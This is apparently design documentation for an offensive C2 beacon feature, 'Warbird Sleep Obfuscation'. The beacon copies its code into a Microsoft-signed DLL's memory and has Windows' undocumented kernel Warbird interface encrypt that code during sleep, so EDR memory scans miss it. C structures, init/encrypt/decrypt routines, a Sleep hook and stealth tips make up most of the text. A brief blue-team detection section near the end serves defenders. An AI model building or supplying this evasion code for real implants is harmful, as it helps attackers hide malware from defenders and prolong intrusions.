# Warbird Sleep Obfuscation

## Overview

Warbird Sleep Obfuscation is a standalone C2 beacon feature that uses Microsoft's undocumented Warbird kernel mechanism to encrypt beacon memory during sleep periods. Unlike traditional sleep obfuscation (Ekko, Foliage, Deathsleep), the encryption/decryption happens in **kernel mode** via `NtQuerySystemInformation(0xB9)`.

This is a **beacon-only feature** - no loader integration required.

## Why This Matters

| Aspect | Traditional Sleep Obfuscation | Warbird Sleep Obfuscation |
|--------|------------------------------|---------------------------|
| Encryption location | Userland | Kernel |
| Mechanism | ROP chains, timers, APCs | NtQuerySystemInformation syscall |
| Detection surface | Timer callbacks, ROP gadgets | Single syscall with encrypted args |
| Memory location | VirtualAlloc'd region | Microsoft-signed DLL memory |
| Encryption algorithm | XOR, RC4, AES | Feistel cipher (Warbird-specific) |

## Technical Foundation

### Warbird Operations

Warbird exposes three operations via `NtQuerySystemInformation` with `SystemCodeFlowTransition` (0xB9):

| Operation | Value | Purpose |
|-----------|-------|---------|
| Decrypt | 1 | Decrypt memory region using Feistel cipher |
| Re-encrypt | 2 | Re-encrypt memory region |
| HeapExecuteCall | 3 | Decrypt + Execute (64KB limit, unreliable) |

For sleep obfuscation, we use **Decrypt (1)** and **Re-encrypt (2)** only.

### Key Requirement: Microsoft-Signed DLL Memory

Warbird validates that the memory region belongs to a Microsoft-signed DLL. The beacon must:

1. Load a Microsoft-signed DLL (e.g., `clipc.dll`, `clipsvc.dll`)
2. Place both the ENCRYPTION_SEGMENT struct AND the data to encrypt in that DLL's memory
3. Use VirtualProtect to make the regions writable

Suitable Microsoft-signed DLLs:
- `clipc.dll` (~180KB)
- `clipsvc.dll` (~90KB)
- `sppobjs.dll` (~1.7MB)
- `clipwinrt.dll` (~2.1MB)

### Required Structures

```c
// Feistel round data - 10 rounds, each with random parameters
typedef struct _FEISTEL64_ROUND_DATA {
    DWORD FunctionID;    // Round function selector (0-30)
    DWORD Rand0;         // Random value 0
    DWORD Rand1;         // Random value 1
    DWORD Rand2;         // Random value 2
} FEISTEL64_ROUND_DATA;

// Encryption segment descriptor
typedef struct _ENCRYPTION_SEGMENT {
    DWORD SegmentOffset;           // Offset from struct start to encrypted data
    DWORD SegmentSize;             // Size of data to encrypt/decrypt
    DWORD RvaToRelocations;        // 0 (not used)
    DWORD SizeOfRelocationBlock;   // 0 (not used)
    DWORD SubSegments;             // 0 (no sub-segments)
    DWORD Flags;                   // 1 = valid segment
    DWORD SubSegmentRelocBlockSize; // 0
    DWORD Reserved;                // 0
    FEISTEL64_ROUND_DATA FeistelRounds[10];  // Cipher configuration
} ENCRYPTION_SEGMENT;

// Warbird operation request
typedef struct _WB_OPERATION {
    DWORD OperationType;     // 1=Decrypt, 2=Re-encrypt
    PVOID OperationParam;    // Pointer to ENCRYPTION_SEGMENT in signed DLL
    PNTSTATUS Result;        // Output status
} WB_OPERATION;
```

### Feistel Cipher

Warbird uses a 10-round Feistel network with 31 possible round functions. Key points:

- **Symmetric**: Same parameters decrypt what was encrypted
- **Round functions**: Each FunctionID (0-30) performs different bit operations
- **Random values**: Rand0, Rand1, Rand2 configure each round
- **Deterministic**: Same rounds + same data = same output

Generate random rounds once at beacon startup, reuse for all sleep cycles.

## Implementation

### Beacon Initialization

```c
typedef struct _WARBIRD_CONTEXT {
    HMODULE hSignedDll;              // Handle to loaded Microsoft-signed DLL
    PVOID pDllBase;                  // Base address of signed DLL
    DWORD dwDllSize;                 // Size of signed DLL

    PVOID pStructLocation;           // Where ENCRYPTION_SEGMENT lives in DLL
    PVOID pDataLocation;             // Where encrypted data lives in DLL
    DWORD dwDataSize;                // Size of data region

    ENCRYPTION_SEGMENT Segment;      // The encryption parameters
    BOOL bIsEncrypted;               // Current state

    // Syscall info
    DWORD dwSyscallNumber;           // SSN for NtQuerySystemInformation
    PVOID pSyscallAddr;              // Address for indirect syscall
} WARBIRD_CONTEXT;

WARBIRD_CONTEXT g_Warbird = {0};

BOOL WarbirdInit(PVOID pBeaconCode, DWORD dwBeaconSize) {
    // 1. Load Microsoft-signed DLL
    g_Warbird.hSignedDll = LoadLibraryA("clipsvc.dll");
    if (!g_Warbird.hSignedDll) return FALSE;

    g_Warbird.pDllBase = (PVOID)g_Warbird.hSignedDll;

    // 2. Find space in DLL for our data
    // Use .text section or find code cave
    // For simplicity, use fixed offset after headers
    DWORD dwStructOffset = 0x1000;  // After PE headers
    DWORD dwDataOffset = 0x2000;    // After struct

    g_Warbird.pStructLocation = (PVOID)((ULONG_PTR)g_Warbird.pDllBase + dwStructOffset);
    g_Warbird.pDataLocation = (PVOID)((ULONG_PTR)g_Warbird.pDllBase + dwDataOffset);
    g_Warbird.dwDataSize = dwBeaconSize;

    // 3. Make regions writable
    DWORD dwOldProt;
    VirtualProtect(g_Warbird.pStructLocation, sizeof(ENCRYPTION_SEGMENT),
                   PAGE_READWRITE, &dwOldProt);
    VirtualProtect(g_Warbird.pDataLocation, dwBeaconSize,
                   PAGE_READWRITE, &dwOldProt);

    // 4. Copy beacon code to signed DLL memory
    memcpy(g_Warbird.pDataLocation, pBeaconCode, dwBeaconSize);

    // 5. Setup ENCRYPTION_SEGMENT
    memset(&g_Warbird.Segment, 0, sizeof(ENCRYPTION_SEGMENT));
    g_Warbird.Segment.SegmentOffset = (DWORD)(
        (ULONG_PTR)g_Warbird.pDataLocation - (ULONG_PTR)g_Warbird.pStructLocation
    );
    g_Warbird.Segment.SegmentSize = dwBeaconSize;
    g_Warbird.Segment.Flags = 1;

    // 6. Generate random Feistel rounds (ONCE, reuse forever)
    for (int i = 0; i < 10; i++) {
        g_Warbird.Segment.FeistelRounds[i].FunctionID = rand() % 31;
        g_Warbird.Segment.FeistelRounds[i].Rand0 = rand();
        g_Warbird.Segment.FeistelRounds[i].Rand1 = rand();
        g_Warbird.Segment.FeistelRounds[i].Rand2 = rand();
    }

    // 7. Resolve NtQuerySystemInformation
    g_Warbird.dwSyscallNumber = GetSSN("NtQuerySystemInformation");
    g_Warbird.pSyscallAddr = GetSyscallAddr("NtQuerySystemInformation");

    g_Warbird.bIsEncrypted = FALSE;
    return TRUE;
}
```

### Re-encrypt (Before Sleep)

```c
#define SystemCodeFlowTransition 185  // 0xB9
#define WB_OPERATION_REENCRYPT 2

NTSTATUS WarbirdReencrypt() {
    if (g_Warbird.bIsEncrypted) {
        return STATUS_SUCCESS;  // Already encrypted
    }

    // Copy ENCRYPTION_SEGMENT to signed DLL memory
    memcpy(g_Warbird.pStructLocation, &g_Warbird.Segment,
           sizeof(ENCRYPTION_SEGMENT));

    // Prepare operation
    NTSTATUS status = 0;
    WB_OPERATION op = {0};
    op.OperationType = WB_OPERATION_REENCRYPT;
    op.OperationParam = g_Warbird.pStructLocation;
    op.Result = &status;

    // Call kernel via syscall
    NTSTATUS result = DoSyscall(
        g_Warbird.dwSyscallNumber,
        g_Warbird.pSyscallAddr,
        SystemCodeFlowTransition,
        &op,
        sizeof(WB_OPERATION),
        NULL
    );

    if (NT_SUCCESS(result) && NT_SUCCESS(status)) {
        g_Warbird.bIsEncrypted = TRUE;
    }

    return result;
}
```

### Decrypt (After Wake)

```c
#define WB_OPERATION_DECRYPT 1

NTSTATUS WarbirdDecrypt() {
    if (!g_Warbird.bIsEncrypted) {
        return STATUS_SUCCESS;  // Already decrypted
    }

    // Copy ENCRYPTION_SEGMENT to signed DLL memory
    memcpy(g_Warbird.pStructLocation, &g_Warbird.Segment,
           sizeof(ENCRYPTION_SEGMENT));

    // Prepare operation
    NTSTATUS status = 0;
    WB_OPERATION op = {0};
    op.OperationType = WB_OPERATION_DECRYPT;
    op.OperationParam = g_Warbird.pStructLocation;
    op.Result = &status;

    // Call kernel via syscall
    NTSTATUS result = DoSyscall(
        g_Warbird.dwSyscallNumber,
        g_Warbird.pSyscallAddr,
        SystemCodeFlowTransition,
        &op,
        sizeof(WB_OPERATION),
        NULL
    );

    if (NT_SUCCESS(result) && NT_SUCCESS(status)) {
        g_Warbird.bIsEncrypted = FALSE;
    }

    return result;
}
```

### Sleep Hook Integration

```c
// Original sleep function pointer
typedef VOID (WINAPI *fnSleep)(DWORD dwMilliseconds);
fnSleep OriginalSleep = NULL;

VOID WINAPI HookedSleep(DWORD dwMilliseconds) {
    // Encrypt before sleep
    WarbirdReencrypt();

    // Actual sleep
    OriginalSleep(dwMilliseconds);

    // Decrypt after wake
    WarbirdDecrypt();
}

// Hook installation (use your preferred hooking method)
BOOL InstallSleepHook() {
    OriginalSleep = (fnSleep)GetProcAddress(GetModuleHandleA("kernel32"), "Sleep");
    // ... install hook (inline, IAT, etc.)
    return TRUE;
}
```

## Memory Layout

```
┌────────────────────────────────────────────────────────────────┐
│ Microsoft-Signed DLL (e.g., clipsvc.dll)                       │
├────────────────────────────────────────────────────────────────┤
│ PE Headers                                                     │
├────────────────────────────────────────────────────────────────┤
│ Offset 0x1000: ENCRYPTION_SEGMENT struct (196 bytes)           │
│   - SegmentOffset = 0x1000 (distance to data)                  │
│   - SegmentSize = beacon size                                  │
│   - FeistelRounds[10] = random cipher config                   │
├────────────────────────────────────────────────────────────────┤
│ Offset 0x2000: Beacon code (encrypted during sleep)            │
│   - When awake: plaintext executable code                      │
│   - When asleep: Feistel-encrypted garbage                     │
├────────────────────────────────────────────────────────────────┤
│ ... rest of DLL ...                                            │
└────────────────────────────────────────────────────────────────┘
```

## Sleep Cycle Flow

```
┌─────────────────────────────────────────────────────────────────┐
│ BEACON RUNNING (plaintext in signed DLL memory)                 │
└──────────────────────────┬──────────────────────────────────────┘
                           │
                           ▼ Sleep() called
┌─────────────────────────────────────────────────────────────────┐
│ WarbirdReencrypt()                                              │
│   1. Copy ENCRYPTION_SEGMENT to signed DLL                      │
│   2. NtQuerySystemInformation(0xB9, op=2)                       │
│   3. Kernel encrypts beacon region                              │
│   4. bIsEncrypted = TRUE                                        │
└──────────────────────────┬──────────────────────────────────────┘
                           │
                           ▼
┌─────────────────────────────────────────────────────────────────┐
│ SLEEPING (Feistel-encrypted garbage in memory)                  │
│   - EDR memory scans see encrypted data                         │
│   - No shellcode signatures visible                             │
│   - Memory is in legitimate Microsoft DLL space                 │
└──────────────────────────┬──────────────────────────────────────┘
                           │
                           ▼ Sleep completes
┌─────────────────────────────────────────────────────────────────┐
│ WarbirdDecrypt()                                                │
│   1. Copy ENCRYPTION_SEGMENT to signed DLL                      │
│   2. NtQuerySystemInformation(0xB9, op=1)                       │
│   3. Kernel decrypts beacon region                              │
│   4. bIsEncrypted = FALSE                                       │
└──────────────────────────┬──────────────────────────────────────┘
                           │
                           ▼
┌─────────────────────────────────────────────────────────────────┐
│ BEACON RUNNING (plaintext again)                                │
└─────────────────────────────────────────────────────────────────┘
```

## Limitations

1. **Windows Version Dependent**
   - Warbird internals change between Windows versions
   - Tested on Windows 10/11
   - May not work on Server editions or older Windows

2. **Microsoft-Signed DLL Required**
   - Must load and use memory from signed DLL
   - DLL must remain loaded during beacon lifetime
   - Some DLLs may be too small for large beacons

3. **Code Section Only**
   - Only encrypts the beacon code
   - Heap, stack, and global data remain in plaintext
   - Beacon state still visible during sleep

4. **State Tracking Critical**
   - Double-encrypt or double-decrypt = corruption/crash
   - Must track encrypted state accurately
   - Handle edge cases (crash during encryption, etc.)

5. **Syscall Visibility**
   - `NtQuerySystemInformation(0xB9)` is unusual
   - Pattern of repeated calls may be detectable
   - Use syscall obfuscation for stealth

## Detection Opportunities (Blue Team)

1. **NtQuerySystemInformation(0xB9) monitoring**
   - Unusual for non-Microsoft processes
   - Cyclic pattern: encrypt → sleep → decrypt → repeat

2. **Microsoft-signed DLL anomalies**
   - VirtualProtect on signed DLL memory
   - Writes to .text section of signed DLL
   - Loaded DLL with no apparent use

3. **Behavioral patterns**
   - Predictable timing: sleep duration matches encrypt/decrypt cycle
   - Same process repeatedly calling 0xB9

4. **Memory forensics**
   - ENCRYPTION_SEGMENT patterns in memory
   - Feistel-encrypted regions at unusual offsets

## Recommendations

1. **Use indirect syscalls** for NtQuerySystemInformation
2. **Randomize sleep times** to avoid pattern detection
3. **Consider encrypting multiple regions** (code + critical data)
4. **Implement key rotation** - new FeistelRounds each cycle
5. **Add jitter** between operations

## Constants Reference

```c
// System information class
#define SystemCodeFlowTransition 185  // 0xB9

// Warbird operations
#define WB_OPERATION_DECRYPT      1
#define WB_OPERATION_REENCRYPT    2
#define WB_OPERATION_HEAPEXECUTE  3  // Unreliable, don't use

// Feistel cipher
#define NUM_FEISTEL_ROUNDS       10
#define NUM_ROUND_FUNCTIONS      31

// Suitable Microsoft-signed DLLs
// clipc.dll, clipsvc.dll, sppobjs.dll, clipwinrt.dll
```
